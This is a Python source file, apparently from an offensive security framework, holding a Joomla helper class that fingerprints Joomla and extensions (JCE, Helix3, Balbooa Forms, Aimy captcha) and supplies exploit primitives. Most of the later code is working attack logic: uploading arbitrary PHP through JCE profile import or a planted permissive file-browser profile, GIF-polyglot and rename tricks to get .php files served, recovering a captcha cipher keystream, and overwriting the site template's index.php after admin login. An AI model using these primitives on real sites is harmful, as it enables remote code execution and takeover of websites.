#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Generic Joomla component fingerprinting and shared exploit primitives."""

from __future__ import annotations

import base64
import html as html_lib
import json
import random
import re
import string
import time
from typing import Any, Dict, List, Optional, Tuple

from core.framework.base_module import BaseModule
from lib.scanner.http.detectors import detect_joomla
from lib.scanner.http.response_validation import is_html_response, is_xml_response, looks_like_html

JCE_PATCHED_VERSION = "2.9.99.5"
HELIX3_PATCHED_VERSION = "3.1.2"
HELIX3_AJAX_PATH = "/index.php?option=com_ajax&plugin=helix3&format=json"
BAFORMS_PATCHED_VERSION = "2.4.1"
BAFORMS_OPTION = "com_baforms"
AIMY_FIRST_VERSION = "18.0"
AIMY_PATCHED_VERSION = "20.1"
AIMY_FORM_PATHS = (
    "/index.php?option=com_users&view=registration",
    "/index.php?option=com_users&view=login",
    "/index.php?option=com_users&view=reset",
    "/index.php?option=com_users&view=remind",
    "/index.php?option=com_contact&view=contact",
    "/index.php?option=com_content&view=article&id=1",
    "/index.php",
    "/",
)
_AIMY_VERSION_RES = (
    re.compile(r"aimy[^\"']{0,40}ver[=:\s]+([0-9]+(?:\.[0-9]+)*)", re.I),
    re.compile(r"captcha-less[^\"']{0,40}([0-9]+(?:\.[0-9]+)*)", re.I),
    re.compile(r"/plugins/system/aimy[^\"']*?/([0-9]+(?:\.[0-9]+)*)/", re.I),
)
INSTALLER_REMOVE_MARKER = 'data-page-name="remove"'
INSTALLER_SETUP_MARKER = 'data-page-name="setup"'
_TEMPLATE_INDEX_FILE_B64 = base64.b64encode(b"/index.php").decode()


class Joomla(BaseModule):
    """Joomla / JCE helper mixin for exploit and scanner modules."""

    _JOOMLA_VERSION_RE = re.compile(
        r'<meta\s+name=["\']generator["\'][^>]+content=["\']Joomla!\s+([0-9.]+)',
        re.IGNORECASE,
    )
    _XML_VERSION_RE = re.compile(r"<version>([^<]+)</version>", re.IGNORECASE)
    _CSRF_PATTERNS = (
        r'"csrf\.token"\s*:\s*"([a-f0-9]{32})"',
        r'<input[^>]*name="([a-f0-9]{32})"[^>]*value="1"',
        r'name="([a-f0-9]{32})"\s+type="hidden"\s+value="1"',
        r'name="token"\s+content="([a-f0-9]{32})"',
        r'data-joomla-token="([a-f0-9]{32})"',
    )

    @staticmethod
    def parse_version_parts(version: str) -> List[int]:
        parts: List[int] = []
        for token in str(version or "").strip().split("."):
            digits = "".join(ch for ch in token if ch.isdigit())
            parts.append(int(digits) if digits else 0)
        return parts

    @classmethod
    def version_less_than(cls, v1: str, v2: str) -> bool:
        if not v1 or not v2:
            return False
        a = cls.parse_version_parts(v1)
        b = cls.parse_version_parts(v2)
        for i in range(max(len(a), len(b))):
            av = a[i] if i < len(a) else 0
            bv = b[i] if i < len(b) else 0
            if av < bv:
                return True
            if av > bv:
                return False
        return False

    @classmethod
    def jce_is_patched(cls, version: str, patched: str = JCE_PATCHED_VERSION) -> bool:
        if not version:
            return False
        return not cls.version_less_than(version, patched)

    @classmethod
    def helix3_is_patched(cls, version: str, patched: str = HELIX3_PATCHED_VERSION) -> bool:
        if not version:
            return False
        return not cls.version_less_than(version, patched)

    @classmethod
    def baforms_is_patched(cls, version: str, patched: str = BAFORMS_PATCHED_VERSION) -> bool:
        if not version:
            return False
        return not cls.version_less_than(version, patched)

    @classmethod
    def aimy_is_patched(cls, version: str, patched: str = AIMY_PATCHED_VERSION) -> bool:
        if not version:
            return False
        return not cls.version_less_than(version, patched)

    @staticmethod
    def aimy_extract_version(html: str) -> str:
        for pattern in _AIMY_VERSION_RES:
            match = pattern.search(html or "")
            if match:
                return match.group(1)
        return ""

    def aimy_version_vulnerable(self, version: str) -> Optional[bool]:
        if not version:
            return None
        if self.version_less_than(version, AIMY_FIRST_VERSION):
            return False
        if not self.version_less_than(version, AIMY_PATCHED_VERSION):
            return False
        return True

    def probe_aimy(self) -> Dict[str, Any]:
        """Fingerprint Aimy Captcha-Less Form Guard from manifests and form pages."""
        for manifest in (
            "/plugins/system/aimycaptcha/aimycaptcha.xml",
            "/plugins/system/aimycaptchaless/aimycaptchaless.xml",
            "/plugins/system/aimy/aimy.xml",
        ):
            response = self.joomla_http_get(manifest, timeout=8)
            if not response or response.status_code != 200:
                continue
            body = response.text or ""
            if "aimy" not in body.lower() and "captcha" not in body.lower():
                continue
            match = self._XML_VERSION_RE.search(body)
            version = match.group(1).strip() if match else None
            return {"found": True, "version": version, "evidence": manifest}

        found = self.aimy_find_form()
        if found:
            return {
                "found": True,
                "version": found.get("version") or None,
                "evidence": found.get("path"),
            }
        return {"found": False, "version": None, "evidence": None}

    def aimy_find_form(
        self,
        form_path: str = "",
        timeout: Optional[float] = None,
    ) -> Optional[Dict[str, Any]]:
        """Return form metadata when a page exposes the Aimy ``clfgd`` field."""
        override = str(form_path or "").strip()
        paths = (
            [override if override.startswith("/") else f"/{override}"]
            if override
            else list(AIMY_FORM_PATHS)
        )
        request_timeout = timeout if timeout is not None else 15

        for path in paths:
            response = self.joomla_http_get(path, timeout=request_timeout)
            if not response or int(response.status_code or 0) != 200:
                continue
            html = response.text or ""
            match = re.search(r'name="clfgd"\s+value="([^"]+)"', html) or re.search(
                r"name='clfgd'\s+value='([^']+)'", html
            )
            if not match:
                if 'name="clfgd"' not in html and "name='clfgd'" not in html:
                    if "clfgd" not in html.lower():
                        continue
                return None
            return {
                "path": path,
                "html": html,
                "clfgd": match.group(1),
                "version": self.aimy_extract_version(html),
            }
        return None

    @staticmethod
    def aimy_recover_keystream(html: str, clfgd_b64: str) -> Optional[bytes]:
        try:
            import base64

            ciphertext = base64.b64decode(clfgd_b64).decode("latin-1")
        except Exception:
            return None

        mark = re.search(r'id="([^"]*_mark)"', html)
        if mark:
            captcha_id = mark.group(1).replace("_mark", "")
        else:
            mark = re.search(
                r"id=['\"]jform_captcha['\"]\s+name=['\"]([^'\"]+)['\"]", html, re.I
            ) or re.search(r'name=["\'](jform_captcha)["\']', html)
            captcha_id = mark.group(1) if mark else None
        if not captcha_id:
            return None

        trap = re.search(
            r'<input[^>]*name="([^"]+)"[^>]*/>\s*<input[^>]*name="clfgd"', html, re.I
        )
        if not trap:
            return None

        mt = int(time.time()) + 7
        plaintext = (
            'O:8:"stdClass":2:{'
            f's:8:"trap_ids";a:2:{{i:0;s:{len(captcha_id)}:"{captcha_id}";'
            f'i:1;s:{len(trap.group(1))}:"{trap.group(1)}";}}'
            f's:2:"mt";i:{mt};}}'
        )
        keystream = bytes(
            ord(ciphertext[index]) ^ ord(plaintext[index])
            for index in range(min(len(ciphertext), len(plaintext)))
        )
        return keystream if len(keystream) > 30 else None

    @staticmethod
    def extract_csrf_token(body: str) -> Optional[str]:
        if not body:
            return None
        for pattern in Joomla._CSRF_PATTERNS:
            match = re.search(pattern, body, re.IGNORECASE)
            if match:
                return match.group(1)
        match = re.search(
            r'<input\s+type="hidden"\s+name="([a-f0-9]{32})"\s+value="1"',
            body,
            re.IGNORECASE,
        )
        if match:
            return match.group(1)
        match = re.search(
            r'<input\s+name="([a-f0-9]{32})"\s+type="hidden"\s+value="1"',
            body,
            re.IGNORECASE,
        )
        return match.group(1) if match else None

    @staticmethod
    def random_stem(prefix: str = "ks", length: int = 6) -> str:
        alphabet = string.ascii_lowercase + string.digits
        return f"{prefix}{''.join(random.choices(alphabet, k=length))}"

    @staticmethod
    def gif_wrap(php: str) -> bytes:
        return b"GIF89a\n" + php.encode("utf-8")

    def joomla_http_get(self, path: str, timeout: Optional[float] = None):
        kwargs: Dict[str, Any] = {"allow_redirects": True}
        if timeout is not None:
            kwargs["timeout"] = timeout
        return self.http_request(method="GET", path=path, **kwargs)

    def probe_joomla(self) -> Dict[str, Any]:
        result: Dict[str, Any] = {"found": False, "version": None}
        response = self.joomla_http_get("/")
        if not response:
            return result

        body = response.text or ""
        if looks_like_html(body):
            return result
        if detect_joomla(response):
            result["found"] = True

        match = self._JOOMLA_VERSION_RE.search(body)
        if match:
            return {"found": True, "version": match.group(1).strip()}

        low = body.lower()
        signs = (
            "/templates/",
            "/media/jui/",
            "/media/system/",
            "/components/com_",
            "/modules/mod_",
            "option=com_",
            "data-joomla-version",
            "joomla-script-options",
        )
        if sum(1 for sign in signs if sign.lower() in low) >= 2:
            result["found"] = True

        for asset in ("/media/system/js/core.js", "/templates/system/css/system.css"):
            asset_resp = self.joomla_http_get(asset, timeout=6)
            if not asset_resp or asset_resp.status_code != 200:
                continue
            asset_body = asset_resp.text or ""
            if looks_like_html(asset_body) or len(asset_body) <= 20:
                continue
            result["found"] = True
            break

        admin = self.joomla_http_get("/administrator/index.php", timeout=6)
        if admin and admin.status_code == 200:
            admin_body = admin.text or ""
            if any(
                marker in admin_body.lower()
                for marker in ("joomla", "form-login", "joomla-administrator", "jform")
            ):
                result["found"] = True
                ver = re.search(r"joomla!?\s*v?([0-9.]+)", admin_body, re.IGNORECASE)
                if ver:
                    return {"found": True, "version": ver.group(1).strip()}

        for manifest in (
            "/administrator/manifests/files/joomla.xml",
            "/administrator/manifest.xml",
            "/language/en-GB/en-GB.xml",
        ):
            manifest_resp = self.joomla_http_get(manifest, timeout=6)
            if not manifest_resp or manifest_resp.status_code != 200:
                continue
            ver = self._XML_VERSION_RE.search(manifest_resp.text or "")
            if ver:
                return {"found": True, "version": ver.group(1).strip()}
            result["found"] = True

        return result

    def probe_helix3(self) -> Dict[str, Any]:
        result: Dict[str, Any] = {"found": False, "version": None}
        for manifest in (
            "/templates/shaper_helix3/templateDetails.xml",
            "/plugins/ajax/helix3/helix3.xml",
            "/plugins/system/helix3/helix3.xml",
        ):
            response = self.joomla_http_get(manifest, timeout=8)
            if not response or response.status_code != 200:
                continue
            body = response.text or ""
            if not is_xml_response(body) and "helix3" not in body.lower():
                continue
            match = self._XML_VERSION_RE.search(body)
            if match:
                result.update({"found": True, "version": match.group(1).strip()})
                break
            if "helix3" in body.lower() or "shaper_helix3" in body.lower():
                result["found"] = True
                break

        if not result["found"]:
            for asset in (
                "/templates/shaper_helix3/css/bootstrap.min.css",
                "/plugins/system/helix3/assets/css/system.css",
            ):
                response = self.joomla_http_get(asset, timeout=6)
                if not response or response.status_code != 200:
                    continue
                body = response.text or ""
                if looks_like_html(body) or len(body) <= 20:
                    continue
                result["found"] = True
                break

        return result

    def helix3_ajax_post(
        self,
        action: str,
        layout_name: Optional[str] = None,
        content: Optional[str] = None,
        template_id: Optional[str] = None,
        settings: Optional[str] = None,
        timeout: Optional[float] = None,
    ):
        data: Dict[str, str] = {f"data[action]": action}
        if layout_name is not None:
            data["data[layoutName]"] = layout_name
        if content is not None:
            data["data[content]"] = content
        if template_id is not None:
            data["data[template_id]"] = template_id
        if settings is not None:
            data["data[settings]"] = settings

        kwargs: Dict[str, Any] = {"data": data}
        if timeout is not None:
            kwargs["timeout"] = timeout
        return self.http_request(method="POST", path=HELIX3_AJAX_PATH, **kwargs)

    @staticmethod
    def helix3_ajax_success(response) -> bool:
        if not response or response.status_code != 200:
            return False
        body = (response.text or "").lower()
        return "success" in body or '"status":true' in body or '"status": true' in body

    def probe_jce(self) -> Dict[str, Any]:
        for manifest in (
            "/plugins/editors/jce/jce.xml",
            "/administrator/components/com_jce/jce.xml",
        ):
            response = self.joomla_http_get(manifest, timeout=6)
            if not response or response.status_code != 200:
                continue
            body = response.text or ""
            if not is_xml_response(body):
                continue
            match = self._XML_VERSION_RE.search(body)
            if match:
                return {"found": True, "version": match.group(1).strip()}
            return {"found": True, "version": None}

        for asset in (
            "/plugins/system/jcemediabox/js/jcemediabox.js",
            "/media/editors/jce/js/editor.min.js",
        ):
            response = self.joomla_http_get(asset, timeout=6)
            if not response or response.status_code != 200:
                continue
            body = response.text or ""
            if looks_like_html(body) or len(body) <= 20:
                continue
            if "jce" not in body.lower():
                continue
            return {"found": True, "version": None}

        explorer = self.joomla_http_get("/index.php?option=com_jce&task=explorer", timeout=6)
        if explorer and explorer.status_code == 200:
            explorer_body = explorer.text or ""
            if not looks_like_html(explorer_body) and "jce" in explorer_body.lower():
                return {"found": True, "version": None}

        return {"found": False, "version": None}

    def probe_baforms(self) -> Dict[str, Any]:
        """Fingerprint Balbooa Forms (com_baforms) and extract version when possible."""
        for manifest in (
            "/administrator/components/com_baforms/baforms.xml",
            "/components/com_baforms/baforms.xml",
        ):
            response = self.joomla_http_get(manifest, timeout=8)
            if not response or response.status_code != 200:
                continue
            body = response.text or ""
            if "baforms" not in body.lower():
                continue
            match = self._XML_VERSION_RE.search(body)
            version = match.group(1).strip() if match else None
            return {"found": True, "version": version, "evidence": manifest}

        for asset in (
            "/components/com_baforms/baforms.php",
            "/media/com_baforms/css/ba-form.css",
            "/media/com_baforms/js/ba-form.js",
        ):
            response = self.joomla_http_get(asset, timeout=6)
            if not response or response.status_code != 200:
                continue
            body = response.text or ""
            if looks_like_html(body) and "baforms" not in body.lower():
                continue
            if len(body) <= 20 and "baforms" not in body.lower():
                continue
            return {"found": True, "version": None, "evidence": asset}

        option_resp = self.joomla_http_get(
            f"/index.php?option={BAFORMS_OPTION}",
            timeout=8,
        )
        if option_resp and option_resp.status_code == 200:
            body = option_resp.text or ""
            if "baforms" in body.lower() or BAFORMS_OPTION in body.lower():
                return {
                    "found": True,
                    "version": None,
                    "evidence": f"/index.php?option={BAFORMS_OPTION}",
                }

        return {"found": False, "version": None, "evidence": None}

    @staticmethod
    def normalize_admin_path(admin_path: str = "/administrator") -> str:
        value = str(admin_path or "/administrator").strip()
        if not value.startswith("/"):
            value = "/" + value
        return value.rstrip("/") or "/administrator"

    @staticmethod
    def parse_installer_json(response) -> Dict[str, Any]:
        if not response:
            return {"error": True, "message": "no response"}
        try:
            body = response.json()
        except ValueError:
            code = getattr(response, "status_code", "?")
            return {
                "error": True,
                "message": f"non-JSON response (HTTP {code})",
                "raw": (getattr(response, "text", "") or "")[:300],
            }
        return body if isinstance(body, dict) else {"error": True, "message": "non-object JSON"}

    def fetch_core_version_manifest(self, admin_path: str = "/administrator") -> Optional[str]:
        base = self.normalize_admin_path(admin_path)
        manifest = f"{base}/manifests/files/joomla.xml"
        response = self.joomla_http_get(manifest, timeout=10)
        if not response or int(response.status_code or 0) != 200:
            return None
        match = self._XML_VERSION_RE.search(response.text or "")
        return match.group(1).strip() if match else None

    def probe_web_installer(self, admin_path: str = "/administrator") -> Dict[str, Any]:
        """Fingerprint reachable /installation/index.php on a possibly installed site."""
        base = self.normalize_admin_path(admin_path)
        info: Dict[str, Any] = {"admin_path": base}

        inst = self.joomla_http_get("/installation/index.php", timeout=10)
        code = int(inst.status_code or 0) if inst else 0
        body = (inst.text or "") if inst else ""
        info["installer_http"] = code
        info["remove_view"] = code == 200 and INSTALLER_REMOVE_MARKER in body
        info["setup_view"] = code == 200 and INSTALLER_SETUP_MARKER in body

        front = self.joomla_http_get("/", timeout=10)
        info["front_http"] = int(front.status_code or 0) if front else 0
        info["front_url"] = getattr(front, "url", "") if front else ""
        front_body = (front.text or "") if front else ""
        info["front_is_installer"] = (
            "/installation/" in (info["front_url"] or "")
            or "Joomla Installer" in front_body
        )

        admin = self.http_request(
            method="GET",
            path=f"{base}/index.php",
            allow_redirects=False,
            timeout=10,
        )
        info["admin_http"] = int(admin.status_code or 0) if admin else 0
        loc = ""
        if admin and getattr(admin, "headers", None):
            loc = str(admin.headers.get("Location", "") or "")
        info["admin_redirect"] = loc
        info["admin_redirects_to_installer"] = "installation" in loc.lower()
        info["version"] = self.fetch_core_version_manifest(base)
        return info

    def joomla_administrator_login(
        self,
        username: str,
        password: str,
        admin_path: str = "/administrator",
        *,
        attempts: int = 4,
        on_retry=None,
    ) -> bool:
        login_path = f"{self.normalize_admin_path(admin_path)}/index.php"
        for attempt in range(1, attempts + 1):
            page = self.http_request(method="GET", path=login_path, allow_redirects=True)
            tok = self.extract_csrf_token((page.text or "") if page else "")
            if not tok:
                if attempt < attempts:
                    time.sleep(2.5)
                continue
            self.http_request(
                method="POST",
                path=login_path,
                data={
                    "option": "com_login",
                    "task": "login",
                    "username": username,
                    "passwd": password,
                    tok: "1",
                    "return": "",
                },
                allow_redirects=True,
            )
            after = self.http_request(method="GET", path=login_path, allow_redirects=True)
            body = (after.text or "") if after else ""
            if 'id="form-login"' not in body and (
                "task=logout" in body or "com_cpanel" in body
            ):
                return True
            if attempt < attempts:
                if on_retry:
                    on_retry(attempt, attempts)
                time.sleep(2.5)
        return False

    def joomla_default_site_template_id(self, admin_path: str = "/administrator") -> Optional[str]:
        base = self.normalize_admin_path(admin_path)
        list_path = f"{base}/index.php?option=com_templates&view=styles&client_id=0"
        response = self.http_request(method="GET", path=list_path, allow_redirects=True)
        text = (response.text or "") if response else ""
        for row in re.split(r"<tr\b", text):
            if "icon-star" in row:
                match = re.search(r"view=template&(?:amp;)?id=(\d+)", row)
                if match:
                    return match.group(1)
        match = re.search(r"view=template&(?:amp;)?id=(\d+)", text)
        return match.group(1) if match else None

    def joomla_template_index_editor_path(
        self, extension_id: str, admin_path: str = "/administrator"
    ) -> str:
        base = self.normalize_admin_path(admin_path)
        return (
            f"{base}/index.php?option=com_templates&view=template"
            f"&id={extension_id}&file={_TEMPLATE_INDEX_FILE_B64}&isMedia=0"
        )

    @staticmethod
    def _parse_template_index_form(html: str) -> Dict[str, Optional[str]]:
        token = Joomla.extract_csrf_token(html or "")
        tag = re.search(r'<input[^>]*name="jform\[filename\]"[^>]*>', html or "")
        filename = None
        if tag:
            match = re.search(r'value="([^"]*)"', tag.group(0))
            filename = match.group(1) if match else None
        source = None
        area = re.search(
            r'<textarea[^>]*name="jform\[source\]"[^>]*>(.*?)</textarea>',
            html or "",
            re.S,
        )
        if area:
            source = html_lib.unescape(area.group(1))
        return {"token": token, "filename": filename, "source": source}

    def joomla_template_read_index(
        self, extension_id: str, admin_path: str = "/administrator"
    ) -> Dict[str, Optional[str]]:
        path = self.joomla_template_index_editor_path(extension_id, admin_path)
        response = self.http_request(method="GET", path=path, allow_redirects=True)
        return self._parse_template_index_form((response.text or "") if response else "")

    def joomla_template_save_index(
        self,
        extension_id: str,
        source: str,
        admin_path: str = "/administrator",
        *,
        token: Optional[str] = None,
        filename: Optional[str] = None,
    ) -> bool:
        editor_path = self.joomla_template_index_editor_path(extension_id, admin_path)
        if not token or not filename:
            form = self.joomla_template_read_index(extension_id, admin_path)
            token = token or form.get("token")
            filename = filename or form.get("filename")
        if not token or not filename:
            return False
        response = self.http_request(
            method="POST",
            path=editor_path,
            data={
                "jform[source]": source,
                "jform[filename]": filename,
                "jform[extension_id]": extension_id,
                "file": _TEMPLATE_INDEX_FILE_B64,
                "isMedia": "0",
                "task": "template.save",
                "option": "com_templates",
                token: "1",
            },
            allow_redirects=True,
        )
        return bool(response and int(response.status_code or 0) == 200)

    def fetch_csrf_token(self) -> Optional[str]:
        response = self.joomla_http_get("/")
        if not response or response.status_code != 200:
            return None
        return self.extract_csrf_token(response.text or "")

    def jce_has_feed(self) -> bool:
        response = self.joomla_http_get("/index.php?option=com_jce&task=cpanel.feed", timeout=6)
        return bool(response and response.status_code == 200 and '"feeds"' in (response.text or ""))

    def jce_profile_import(self, token: str, filename: str, body: str) -> bool:
        response = self.http_request(
            method="POST",
            path="/index.php?option=com_jce",
            data={"task": "profiles.import", token: "1"},
            files={"profile_file": (filename, body.encode("utf-8"), "application/xml")},
            timeout=12,
        )
        return bool(response and response.status_code == 200)

    def jce_import_permissive_browser_profile(self, token: str) -> bool:
        profile_name = self.random_stem("KS")
        params = json.dumps(
            {
                "browser": {
                    "filetypes": "images=jpg,jpeg,png,gif;files=php,txt,gif",
                    "upload": {
                        "max_size": "102400",
                        "validate_mimetype": "0",
                        "add_random": "0",
                    },
                    "features": {
                        "upload": 1,
                        "folder": {"rename": 1},
                        "file": {"rename": 1},
                    },
                }
            }
        )
        xml = (
            '<?xml version="1.0"?><jce><profiles><profile>'
            f"<name>{profile_name}</name><published>1</published>"
            "<ordering>-99999</ordering><area>0</area>"
            "<device>desktop,tablet,phone</device>"
            "<components></components><users></users>"
            "<types>1,8</types><rows><![CDATA[[]]]></rows>"
            "<plugins>browser,image,media,link,file</plugins>"
            f"<params><![CDATA[{params}]]></params>"
            "</profile></profiles></jce>"
        )
        response = self.http_request(
            method="POST",
            path="/index.php?option=com_jce",
            data={"task": "profiles.import", token: "1"},
            files={"profile_file": ("profile.xml", xml.encode("utf-8"), "application/xml")},
            timeout=12,
        )
        if not response or response.status_code != 200:
            return False
        try:
            payload = json.loads(response.text or "")
        except Exception:
            return False
        for bucket in ("message", "error"):
            for message in payload.get("messages", {}).get(bucket, []):
                if "imported successfully" in str(message).lower():
                    return True
        return False

    def jce_browser_upload(
        self,
        token: str,
        filename: str,
        data: bytes,
        content_type: str,
    ) -> bool:
        response = self.http_request(
            method="POST",
            path=f"/index.php?option=com_jce&task=plugin.rpc&plugin=browser&{token}=1",
            data={
                "method": "upload",
                "upload-dir": "",
                "name": filename,
                token: "1",
            },
            files={"file": (filename, data, content_type)},
            timeout=12,
        )
        return bool(response and response.status_code == 200)

    def jce_browser_rename(self, token: str, stem: str, from_ext: str) -> Optional[str]:
        rpc = json.dumps(
            {
                "id": "rn",
                "method": "renameItem",
                "params": [f"{stem}.{from_ext}", f"{stem}.php"],
            }
        )
        response = self.http_request(
            method="POST",
            path=f"/index.php?option=com_jce&task=plugin.rpc&plugin=browser&{token}=1",
            data={token: "1", "json": rpc},
            headers={"X-Requested-With": "XMLHttpRequest"},
            timeout=12,
        )
        if not response:
            return None
        time.sleep(0.3)
        for ext in ("php", f"php.{from_ext}"):
            check = self.joomla_http_get(f"/images/{stem}.{ext}", timeout=6)
            if check and check.status_code == 200:
                return ext
        return None

    def jce_upload_php(
        self,
        token: str,
        php_source: str,
        stem: Optional[str] = None,
    ) -> Optional[Dict[str, str]]:
        """
        Upload arbitrary PHP via JCE profile import or browser chain.

        Returns ``{path, filename, vector}`` when a reachable path is found.
        """
        stem = stem or self.random_stem()
        filename = f"{stem}.xml.php"

        if self.jce_profile_import(token, filename, php_source):
            time.sleep(0.3)
            for path in (f"/tmp/{filename}", f"/{filename}"):
                check = self.joomla_http_get(path, timeout=8)
                if check and check.status_code == 200:
                    return {"path": path, "filename": filename, "vector": "profile_import"}

        if not self.jce_has_feed():
            return None
        if not self.jce_import_permissive_browser_profile(token):
            return None
        time.sleep(0.3)

        variants: Tuple[Tuple[str, bytes, str], ...] = (
            (f"{stem}.php", php_source.encode("utf-8"), "text/plain"),
            (f"{stem}.php", self.gif_wrap(php_source), "image/gif"),
            (f"{stem}.phtml", php_source.encode("utf-8"), "text/plain"),
            (f"{stem}.php5", php_source.encode("utf-8"), "text/plain"),
        )
        for upload_name, data, content_type in variants:
            if not self.jce_browser_upload(token, upload_name, data, content_type):
                continue
            time.sleep(0.3)
            ext = upload_name.rsplit(".", 1)[-1]
            path = f"/images/{stem}.{ext}"
            check = self.joomla_http_get(path, timeout=6)
            if check and check.status_code == 200:
                return {"path": path, "filename": f"{stem}.{ext}", "vector": "browser_upload"}

        gif_name = f"{stem}.gif"
        if self.jce_browser_upload(token, gif_name, self.gif_wrap(php_source), "image/gif"):
            time.sleep(0.3)
            renamed = self.jce_browser_rename(token, stem, "gif")
            if renamed:
                return {
                    "path": f"/images/{stem}.{renamed}",
                    "filename": f"{stem}.{renamed}",
                    "vector": "browser_rename",
                }

        return None
